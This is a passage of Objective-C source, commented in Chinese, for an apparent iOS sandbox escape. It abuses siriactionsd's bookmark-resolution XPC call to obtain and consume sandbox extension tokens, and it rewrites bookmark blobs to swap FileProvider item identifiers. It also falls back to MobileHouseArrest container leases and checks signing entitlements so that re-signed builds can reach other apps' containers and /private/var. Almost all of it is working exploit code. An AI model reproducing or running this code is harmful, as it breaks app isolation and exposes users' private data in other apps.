            if (CFGetTypeID(v) == CFBooleanGetTypeID())
                cached = CFBooleanGetValue((CFBooleanRef)v);
            else if (CFGetTypeID(v) == CFStringGetTypeID())
                cached = ((__bridge NSString *)v).length > 0;
            else
                cached = YES;
            CFRelease(v);
        }
        CFRelease(t);
    });
    return cached;
}

// ★ build282：通用 entitlement 读取。
//
// 为什么需要它：`siri=0` 有好几种成因（证书没勾 Siri 能力 / App ID 是通配符 /
// 重签工具把 entitlements 换成了它自己的），只看一个布尔值分不出来，
// 而这几种的处置方式完全不同（换证书 vs 换显式 App ID vs 关掉「修改 Bundle ID」）。
// 把 application-identifier 一并读出来，界面上就能一眼定位。
NSString *hd_entitlement_text(NSString *key) {
    if (!key.length) return @"";
    void *h = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY);
    if (!h) return @"";
    typedef void *(*HDCreateFn)(CFAllocatorRef);
    typedef CFTypeRef (*HDEntFn)(void *, CFStringRef, CFErrorRef *);
    HDCreateFn create = (HDCreateFn)dlsym(h, "SecTaskCreateFromSelf");
    HDEntFn entFn = (HDEntFn)dlsym(h, "SecTaskCopyValueForEntitlement");
    if (!create || !entFn) return @"";
    void *t = create(kCFAllocatorDefault);
    if (!t) return @"";
    CFTypeRef v = entFn(t, (__bridge CFStringRef)key, NULL);
    NSString *out = @"";
    if (v) {
        if (CFGetTypeID(v) == CFStringGetTypeID()) {
            out = [NSString stringWithString:(__bridge NSString *)v];
        } else if (CFGetTypeID(v) == CFBooleanGetTypeID()) {
            out = CFBooleanGetValue((CFBooleanRef)v) ? @"true" : @"false";
        } else if (CFGetTypeID(v) == CFArrayGetTypeID()) {
            NSArray *arr = (__bridge NSArray *)v;
            out = [arr componentsJoinedByString:@","];
        }
        CFRelease(v);
    }
    CFRelease(t);
    return out;
}

NSDictionary<NSString *, id> *hd_signing_summary(void) {
    NSString *appID = hd_entitlement_text(@"application-identifier");
    NSString *team = hd_entitlement_text(@"com.apple.developer.team-identifier");
    NSString *bundle = [[NSBundle mainBundle] bundleIdentifier] ?: @"";
    NSString *ks = hd_entitlement_text(@"keychain-access-groups");

    // appID 形如 `TEAMID.bundle.id`。拆开发给界面，省得用户自己数前缀。
    NSString *appIDBundle = @"";
    NSRange dot = [appID rangeOfString:@"."];
    if (dot.location != NSNotFound && dot.location + 1 < appID.length) {
        appIDBundle = [appID substringFromIndex:dot.location + 1];
    }

    // ★ build284：通配符单独判。
    //
    // 免费 Apple ID（个人团队）和不少重签工具用的是 `TEAMID.*`。这种 identity
    // 过得了「能不能装」，但过不了 SiriKit 的 VCAccessSpecifier —— 它要求
    // 显式 App ID 才能把 `com.apple.developer.siri` 放进 profile。
    // 以前这一档被归进「不一致」，用户会以为是自己勾错了「修改 Bundle ID」，
    // 于是反复重装也修不好。这里必须说清楚是「证书类型不对」。
    BOOL wildcard = ([appIDBundle isEqualToString:@"*"]
                     || [appIDBundle hasSuffix:@".*"]
                     || [appID hasSuffix:@".*"]);

    // 证书类型：免费个人团队/开发签 = get-task-allow；TestFlight/商店 = beta-reports-active；
    // 两者都没有 = 企业 / AdHoc（全能签常用）。
    NSString *getTask = hd_entitlement_text(@"get-task-allow");
    NSString *beta = hd_entitlement_text(@"beta-reports-active");
    NSString *certKind;
    if (getTask.length && ![getTask isEqualToString:@"false"]) {
        certKind = @"开发签名（个人团队 / 免费 Apple ID）";
    } else if (beta.length && ![beta isEqualToString:@"false"]) {
        certKind = @"App Store / TestFlight 签名";
    } else {
        certKind = @"企业 / AdHoc 签名（全能签一类）";
    }

    BOOL siri = hd_siri_entitled();
    BOOL mcm = hd_mcm_ready();
    BOOL match = (appIDBundle.length && bundle.length
                  && [appIDBundle isEqualToString:bundle]);

    NSString *verdict;
    if (!appID.length) {
        verdict = @"读不到 application-identifier —— 这份安装的签名不完整，任何 XPC 都会被拒";
    } else if (wildcard) {
        verdict = [NSString stringWithFormat:
                   @"通配符 App ID（%@）—— SiriKit 只认显式 App ID，"
                   @"hotd0g 一定被拒；请用显式 App ID 重新签名", appID];
    } else if (!match) {
        verdict = [NSString stringWithFormat:
                   @"签名身份(%@) 与 App 包名(%@) 不一致 —— siriactionsd 会直接断连；"
                   @"重签时不要勾「修改 Bundle ID」，让两边保持一致",
                   appIDBundle, bundle];
    } else if (!siri && !mcm) {
        verdict = @"签名没带 com.apple.developer.siri，也没有 MCM 身份 —— "
                  @"hotd0g 在 daemon 门口就被拒，所有路径必然超时（需换带 Siri 能力的证书重签）";
    } else if (!siri) {
        verdict = [NSString stringWithFormat:
                   @"App ID 一致，但没有 Siri 能力；本机走 MobileHouseArrest（只能到容器，"
                   @"覆盖不到别的 App 的壁纸库）· 证书类型：%@", certKind];
    } else {
        verdict = @"签名体检通过（App ID 一致 + 带 Siri 能力）";
    }

    return @{ @"appID": appID ?: @"",
              @"appIDBundle": appIDBundle,
              @"bundleID": bundle,
              @"team": team ?: @"",
              @"keychain": ks ?: @"",
              @"siri": @(siri),
              @"mcm": @(mcm),
              @"match": @(match),
              @"wildcard": @(wildcard),
              @"certKind": certKind,
              @"getTaskAllow": getTask ?: @"",
              @"betaReports": beta ?: @"",
              @"verdict": verdict,
              @"os": [[NSProcessInfo processInfo] operatingSystemVersionString] ?: @"" };
}

NSDictionary *hd_grant(NSString *path) {
    // ★ build267：先走 MobileHouseArrest / ContainerManager。
    //
    //  build264–266 的真机取证已经把 hotd0g 判死：siriactionsd 在
    //  -[VCXPCServer listener:shouldAcceptNewConnection:] 里用
    //  VCAccessSpecifier 拒收，allowConnection=0、entitlements 为空，
    //  原因是签名缺 com.apple.developer.siri（企业证书不可能有）。
    //  同一条链路上 resolveBookmarkData 永远 no reply，再改代码都无解。
    //
    //  ContainerManager 不看 entitlement，只认签名身份
    //  `com.apple.mobile.MobileHouseArrest`，改 bundle id 即得容器租约。
    //
    //  ★ build271：但先看 siri。如果这份签名真的带进了
    //  com.apple.developer.siri（老板的证书 profile 里有），hotd0g 就是
    //  能动 /private/var 整片的那条路，比 MCM 覆盖广得多 —— 优先走它。
    //  只有没 siri 时才退 MCM，绝不能两条都不试。
    BOOL siri = hd_siri_entitled();
    if (!siri && hd_mcm_active()) {
        NSDictionary *before = hd_status(path);
        NSDictionary *m = hd_mcm_grant(path);
        if ([m[@"ok"] boolValue]) {
            NSDictionary *after = hd_status(path);
            L(@"mcm-grant %@ -> root=%@ stage=%@ readable=%@ writable=%@",
              path, m[@"root"], m[@"stage"], after[@"readable"], after[@"writable"]);
            BOOL readable = [after[@"readable"] boolValue];
            BOOL writable = [after[@"writable"] boolValue];
            return @{ @"ok": @(readable || writable || [m[@"stage"] isEqualToString:@"ready"]),
                      @"stage": @"mcm",
                      @"resolvedPath": path,
                      @"tokenClass": @"mcm-lease",
                      @"tokenBytes": @0,
                      @"handle": @(-2),
                      @"gainedAccess": @(![before[@"readable"] boolValue] && readable),
                      @"backend": @"mcm",
                      @"before": before,
                      @"after": after,
                      @"detail": [NSString stringWithFormat:@"MobileHouseArrest 租约（%@）", m[@"stage"] ?: @"?"] };
        }
        L(@"mcm-grant %@ -> FAIL stage=%@ err=%@", path, m[@"stage"], m[@"err"]);
        // ★ build271：身份是 MobileHouseArrest 时**不再退 hotd0g**。
        //   hotd0g 已被真机判死（resolveBookmarkData 永远 no reply），退过去
        //   的代价是每条路径干等 8 秒 —— 这正是界面上「一直打圈」的原因。
        //   失败就直接把 MCM 的真实原因回报给上层。
        return @{ @"ok": @NO, @"stage": @"mcm", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-2), @"backend": @"mcm",
                  @"error": [NSString stringWithFormat:@"MobileHouseArrest %@：%@",
                             m[@"stage"] ?: @"?", m[@"err"] ?: @"?"],
                  @"detail": [NSString stringWithFormat:@"MobileHouseArrest %@：%@",
                              m[@"stage"] ?: @"?", m[@"err"] ?: @"?"] };
    }

    if (!gProxy || !ConnAlive()) {
        NSDictionary *c = hd_connect();
        if (![c[@"ok"] boolValue])
            return @{ @"ok": @NO, @"stage": @"connect", @"tokenClass": @"none",
                      @"tokenBytes": @0, @"handle": @(-1),
                      @"error": c[@"error"] ?: @"connect failed" };
    }

    NSDictionary *before = hd_status(path);
    L(@"grant %@", path);
    L(@"  BEFORE exists=%@ readable=%@ writable=%@ listable=%@ entries=%@ errno=%@",
      before[@"exists"], before[@"readable"], before[@"writable"],
      before[@"listable"], before[@"entryCount"], before[@"errnoValue"]);

    // ★ build276：lstat 失败不再直接判死 —— 对齐 blobswap 的 bs_grant。
    //
    //   bs_grant 从头到尾**不对目标路径做任何 stat**：它只拿目标算 relative，
    //   bookmark 来自 carrier。我们这里以前一 lstat 不到就 return，
    //   结果是「目标在别的 App 容器里」这种最正常的情况反而第一个撞墙，
    //   连后面 photos 穿越 / bookmark 的真实错误码都看不到。
    //   errno=2 只说明「当前没权限看」，不说明「这条通道不行」。
    if (![before[@"exists"] boolValue]) {
        L(@"  lstat failed (errno=%@) —— 不再是硬失败，继续按 blobswap 的方式尝试",
          before[@"errnoValue"]);
    }

    NSError *bmErr = nil;
    NSURL *target = [NSURL fileURLWithPath:path];
    NSData *bm = [target bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil
                                   relativeToURL:nil error:&bmErr];
    if (!bm.length) {
        L(@"  bookmarkDataWithOptions failed: %@ %ld", bmErr.domain, (long)bmErr.code);
        return @{ @"ok": @NO, @"stage": @"bookmark", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": [NSString stringWithFormat:@"%@ %ld — UNTESTED, not denied",
                             bmErr.domain, (long)bmErr.code] };
    }
    L(@"  bookmark built: %lu B", (unsigned long)bm.length);

    __block NSData *scope = nil;
    __block NSString *resolved = nil;
    __block NSString *xerr = nil;
    __block NSString *wrapperClass = nil;

    // ★ build259：自愈重试。
    // 真机上的形态是：连接被某次调用连坐弄死 → 之后所有 grant 都 no reply。
    // 这里改成「没回复 + 链路已死 → 重建连接再试一次」，
    // 因为一次 grant 失败并不代表这个漏洞不行，可能只是这条连接被前一个调用带走了。
    BOOL replied = NO;
    for (int attempt = 1; attempt <= 2; attempt++) {
        dispatch_semaphore_t sem = dispatch_semaphore_create(0);
        [gProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *bookmark, NSError *error) {
            id wo = (id)w;
            if (wo) {
                wrapperClass = NSStringFromClass([wo class]);
                @try {
                    scope = [wo valueForKey:@"scope"];
                    resolved = [[wo valueForKey:@"url"] path];
                } @catch (NSException *ex) {
                    xerr = [NSString stringWithFormat:@"KVC on wrapper: %@", ex.reason];
                }
            }
            if (error) xerr = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
            dispatch_semaphore_signal(sem);
        }];
        double waitS = gResolveTimeout > 0.2 ? gResolveTimeout : 0.2;
        replied = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(waitS * NSEC_PER_SEC))) == 0;
        if (replied) break;
        BOOL aliveNow = ConnAlive();
        L(@"  resolveBookmarkData -> NO REPLY within %.1fs（第 %d 次，链路 %@）",
          waitS, attempt, aliveNow ? @"还活着" : @"已断");
        if (aliveNow) break;        // 链路活着只是不回 —— 那是权限静默丢弃，重试没意义
        if (attempt == 1) {
            L(@"  连接被前面的调用连坐弄死了，重建一条再试一次");
            hd_reset_connection();
            NSDictionary *rc = hd_connect();
            if (![rc[@"ok"] boolValue]) {
                L(@"  重建失败：%@", rc[@"error"] ?: @"?");
                break;
            }
        }
    }
    if (!replied) {
        return @{ @"ok": @NO, @"stage": @"timeout", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": @"no reply within 8s（连接重建后仍无回复）" };
    }
    L(@"  resolveBookmarkData -> wrapper=%@ url=%@ scope=%luB error=%@",
      wrapperClass ?: @"nil", resolved ?: @"nil", (unsigned long)scope.length, xerr ?: @"none");

    if (!scope.length) {
        // Only NSPOSIXErrorDomain 1 back from the daemon is a real denial.
        return @{ @"ok": @NO, @"stage": @"no-token", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before,
                  @"after": hd_status(path),
                  @"resolvedPath": resolved ?: @"",
                  @"error": xerr ?: @"no scope token in reply" };
    }

    NSString *cls = TokenClass(scope);
    NSMutableData *z = [scope mutableCopy];
    char nul = 0;
    [z appendBytes:&nul length:1];
    int64_t handle = sandbox_extension_consume((const char *)z.bytes);
    L(@"  token class=%@ (%lu B), sandbox_extension_consume -> %lld", cls, (unsigned long)scope.length, handle);

    NSDictionary *after = hd_status(path);
    L(@"  AFTER  readable=%@ writable=%@ listable=%@ entries=%@",
      after[@"readable"], after[@"writable"], after[@"listable"], after[@"entryCount"]);

    BOOL gainedRead = (![before[@"listable"] boolValue] && [after[@"listable"] boolValue]) ||
                      (![before[@"readable"] boolValue] && [after[@"readable"] boolValue]);
    L(@"  >>> %@", gainedRead ? @"NEW ACCESS (was denied before the grant)"
                              : @"already accessible before the grant — not a new win");

    return @{ @"ok": @(handle > 0 || [after[@"listable"] boolValue] || [after[@"readable"] boolValue]),
              @"stage": @"done",
              @"resolvedPath": resolved ?: path,
              @"tokenClass": cls,
              @"tokenBytes": @(scope.length),
              @"handle": @(handle),
              @"gainedAccess": @(gainedRead),
              @"tokenPreview": TokenPreview(scope),
              @"before": before,
              @"after": after };
}




NSDictionary *hd_identity(void) {
    struct utsname u;
    uname(&u);
    NSOperatingSystemVersion v = [NSProcessInfo processInfo].operatingSystemVersion;
    NSString *build = @"";
    size_t len = 0;
    if (sysctlbyname("kern.osversion", NULL, &len, NULL, 0) == 0 && len) {
        char *b = malloc(len);
        if (b && sysctlbyname("kern.osversion", b, &len, NULL, 0) == 0) build = @(b);
        free(b);
    }
    return @{
        @"machine": @(u.machine),
        @"os": [NSString stringWithFormat:@"%ld.%ld.%ld", (long)v.majorVersion,
                (long)v.minorVersion, (long)v.patchVersion],
        @"build": build,
        @"bundleID": [NSBundle mainBundle].bundleIdentifier ?: @"",
        @"pid": @(getpid()),
        @"uid": @(getuid()),
    };
}

#pragma mark - synchronous bookmark resolution


/// One synchronous resolveBookmarkData: round trip against the live proxy.
static BOOL ResolveOnceTimeoutOnProxy(id proxy, NSData *bm, NSString **outURL, NSData **outScope,
                                       NSString **outErr, NSTimeInterval timeout) {
    if (!proxy) { if (outErr) *outErr = @"no proxy"; return NO; }
    __block NSString *url = nil, *err = nil;
    __block NSData *scope = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [proxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        id wo = (id)w;
        if (wo) {
            @try {
                scope = [wo valueForKey:@"scope"];
                url = [[wo valueForKey:@"url"] path];
            } @catch (NSException *ex) { err = ex.reason; }
        }
        if (e) err = [NSString stringWithFormat:@"%@ %ld %@", e.domain, (long)e.code,
                      e.localizedDescription ?: @""];
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0) {
        if (outErr) *outErr = [NSString stringWithFormat:@"no reply within %.2fs", timeout];
        return NO;
    }
    if (outURL) *outURL = url;
    if (outScope) *outScope = scope;
    if (outErr) *outErr = err;
    return scope.length > 0;
}

static BOOL ResolveOnceTimeout(NSData *bm, NSString **outURL, NSData **outScope,
                               NSString **outErr, NSTimeInterval timeout) {
    return ResolveOnceTimeoutOnProxy(gProxy, bm, outURL, outScope, outErr, timeout);
}

static int64_t ConsumeScope(NSData *scope) {
    if (!scope.length) return -1;
    NSMutableData *z = [scope mutableCopy];
    char nul = 0; [z appendBytes:&nul length:1];
    return sandbox_extension_consume((const char *)z.bytes);
}

static NSData *BookmarkFor(NSString *path, NSString **outErr) {
    NSError *e = nil;
    NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                       includingResourceValuesForKeys:nil
                                                        relativeToURL:nil error:&e];
    if (!bm.length && outErr)
        *outErr = [NSString stringWithFormat:@"%@ %ld", e.domain, (long)e.code];
    return bm;
}

#pragma mark - bookmark blob structure

static uint32_t BMRead32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

#pragma mark - bookmark record lookup

/// Record offset for a TOC key, or UINT32_MAX. Walks the whole TOC chain.
static uint32_t BMKeyOffset(NSData *bm, NSUInteger hdr, uint32_t key) {
    BOOL ok = YES;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next  = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(bm, e, &ok);
            uint32_t o = BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

#pragma mark - bookmark serializer

/// Re-serializes a bookmark, preserving its header and TOC chain. Array records (0x0601)
/// hold child offsets, so children are emitted first and the offsets rewritten.
static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad);

/// Appends one record and returns its new offset (relative to hdr).
static uint32_t BMAppend(NSMutableData *body, uint32_t type, const void *data, uint32_t len) {
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len), t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    // The leaf is emitted fresh, at its new length, and must not be memoised
    // against the old offset in case the same string record is shared.
    if (oldOff == leafOldOff && leafReplacement) {
        return BMAppend(body, leafType, leafReplacement.bytes, (uint32_t)leafReplacement.length);
    }
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len  = BMRead32(src, base, &ok);
    uint32_t type = BMRead32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = BMRead32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(BMEmit(src, hdr, c, body, memo, leafOldOff, leafReplacement,
                                        leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = BMAppend(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = BMAppend(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

#pragma mark - the FileProvider item identifier (bookmark key 0x2070)

/// Raw bytes of the record a TOC key points at, with its type. Nil when the key is absent.
static NSData *BMRecordFor(NSData *bm, uint32_t key, uint32_t *outType) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = BMKeyOffset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len  = BMRead32(bm, base, &ok);
    uint32_t type = BMRead32(bm, base + 4, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    if (outType) *outType = type;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

#pragma mark - build266 · bookmark 真身：把 TOC 全表列出来

/// 我们一直用「找不到 0x2070」来判定「没有载体」，但那句话有个致命歧义：
/// 到底是这份 bookmark 里本来就没有 fp: 记录，还是 TOC 根本走不通（格式变了）？
/// 这两件事的修法完全相反，所以必须把整张 TOC 原样打出来。
static NSString *HDBMKeysOf(NSData *bm) {
    if (bm.length < 20) return @"太短";
    char mg[5] = {0}; memcpy(mg, bm.bytes, 4);
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok) return @"读不到 header offset";
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    if (!ok) return [NSString stringWithFormat:@"magic=%s hdr=%u 但读不到 TOC", mg, hdr];
    NSMutableArray *rows = [NSMutableArray array];
    [rows addObject:[NSString stringWithFormat:@"magic=%s size=%lu hdr=%u toc=%u",
                     mg, (unsigned long)bm.length, hdr, tocOff]];
    uint32_t off = tocOff;
    int guard = 0;
    while (off && ok && guard++ < 8) {
        if ((NSUInteger)hdr + off + 20 > bm.length) { [rows addObject:@"TOC 越界"]; break; }
        NSUInteger t = hdr + off;
        uint32_t tid   = BMRead32(bm, t + 8, &ok);
        uint32_t next  = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok) { [rows addObject:@"TOC 读失败"]; break; }
        [rows addObject:[NSString stringWithFormat:@"TOC@%u id=%u next=%u count=%u",
                         off, tid, next, count]];
        if (count > 256) { [rows addObject:@"count 异常，放弃"]; break; }
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(bm, e, &ok);
            uint32_t o = BMRead32(bm, e + 4, &ok);
            if (!ok) { [rows addObject:@"entry 越界"]; break; }
            NSUInteger base = hdr + o;
            uint32_t len  = BMRead32(bm, base, &ok);
            uint32_t type = BMRead32(bm, base + 4, &ok);
            NSString *preview = @"";
            if (ok && base + 8 + len <= bm.length && len <= 400) {
                NSData *rec = [bm subdataWithRange:NSMakeRange(base + 8, len)];
                NSString *s = [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding];
                if (!s.length) s = [[NSString alloc] initWithData:rec
                                                         encoding:NSUTF16LittleEndianStringEncoding];
                if (s.length && [s canBeConvertedToEncoding:NSASCIIStringEncoding]) {
                    preview = s.length > 180 ? [NSString stringWithFormat:@"%@…", [s substringToIndex:180]] : s;
                } else if (len == 4) {
                    uint32_t v = 0; [rec getBytes:&v length:4];
                    preview = [NSString stringWithFormat:@"u32=%u", v];
                }
            }
            [rows addObject:[NSString stringWithFormat:@"  0x%04x type=0x%04x len=%u %@",
                             k, type, len, preview]];
        }
        off = next;
    }
    return [rows componentsJoinedByString:@"\n"];
}

/// daemon 真正用的那个协议，在 iOS 27 上到底长什么样。
/// 上游那条注释早就点明：「reply 的参数个数对不上，就会得到一个误导性的 4097」。
/// 我们把运行时协议里的方法名和 type encoding 原样读出来，签名一变立刻现形。
static NSString *HDProtocolDump(void) {
    Protocol *p = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    if (!p) return @"NSProtocolFromString 拿不到 VCVoiceShortcutManagerXPCInterface";
    NSMutableArray *names = [NSMutableArray array];
    NSMutableArray *detail = [NSMutableArray array];
    for (int req = 1; req >= 0; req--) {
        unsigned int n = 0;
        struct objc_method_description *list =
            protocol_copyMethodDescriptionList(p, req ? YES : NO, YES, &n);
        if (!list) continue;
        for (unsigned int i = 0; i < n; i++) {
            const char *sel = list[i].name ? sel_getName(list[i].name) : NULL;
            if (!sel) continue;
            [names addObject:[NSString stringWithUTF8String:sel]];
            if (strstr(sel, "Bookmark") || strstr(sel, "VoiceShortcuts")
                || strstr(sel, "FilePath") || strstr(sel, "resolve")) {
                [detail addObject:[NSString stringWithFormat:@"  %s -> %s", sel,
                                   list[i].types ?: "?"]];
            }
        }
        free(list);
    }
    NSMutableArray *out = [NSMutableArray array];
    [out addObject:[NSString stringWithFormat:@"协议共 %lu 个方法", (unsigned long)names.count]];
    if (detail.count) [out addObject:@"— 与 bookmark / 解析相关 —"];
    [out addObjectsFromArray:detail];
    if (!detail.count) [out addObject:@"⚠️ 协议里找不到任何 resolveBookmark / resolve 方法 —— 名字变了"];
    return [out componentsJoinedByString:@"\n"];
}

/// Full rebuild replacing ONE TOC key's record wholesale (any length/type), or dropping it.

static NSData *RebuildWithKey(NSData *src, uint32_t key, NSData *newRec,
                              uint32_t newType, BOOL drop, NSString **err) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) { if (err) *err = @"bad header"; return nil; }
    uint32_t targetOff = BMKeyOffset(src, hdr, key);
    if (targetOff == UINT32_MAX && drop) {
        if (err) *err = [NSString stringWithFormat:@"key 0x%04x absent", key];
        return nil;
    }

    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = BMRead32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = BMRead32(src, t + 8, &ok), next = BMRead32(src, t + 12, &ok);
        uint32_t count = BMRead32(src, t + 16, &ok);
        if (!ok || count > 256) { if (err) *err = @"bad TOC"; return nil; }
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(src, e, &ok), o = BMRead32(src, e + 4, &ok);
            if (!ok) { if (err) *err = @"bad TOC entry"; return nil; }
            if (drop && k == key) continue;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) { if (err) *err = @"no TOC"; return nil; }
    if (targetOff == UINT32_MAX && newRec) {
        NSMutableArray *primary = tocEntries[0];
        if (primary.count >= 256) { if (err) *err = @"primary TOC full"; return nil; }
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue], o = [kv[1] unsignedIntValue];
            uint32_t n = BMEmit(src, hdr, o, body, memo,
                                newRec ? targetOff : UINT32_MAX, newRec, newType, &bad);
            if (bad) { if (err) *err = @"record walk failed"; return nil; }
            [ne addObject:@[@(k), @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4)
                        withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *outBM = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [outBM appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)outBM.length);
    [outBM replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return outBM;
}

/// Resolve and report which URL came back - the whole point of the swap tests is WHICH
/// path the daemon hands back, not merely whether it succeeded.


/// Swap one `fp:` identifier's item component, keeping everything else - including the
/// 32-byte base64 prefix - byte for byte.


static NSString *FPIDMake(NSString *blob, NSString *provider, NSString *domain, NSString *item) {
    return [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain, item];
}

#pragma mark - fsgetpath

#include <sys/syscall.h>
#include <sys/mount.h>

#ifndef SYS_fsgetpath
#define SYS_fsgetpath 557
#endif

/// fsgetpath(buf, buflen, fsid*, objid) -> length, or -1/errno.
static long FsGetPath(char *buf, size_t len, fsid_t fsid, uint64_t objid) {
    return syscall(SYS_fsgetpath, buf, len, &fsid, objid);
}

#pragma mark - inode sweep as a capability

static NSArray<NSDictionary *> *gSweep = nil;

static NSLock *SweepLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
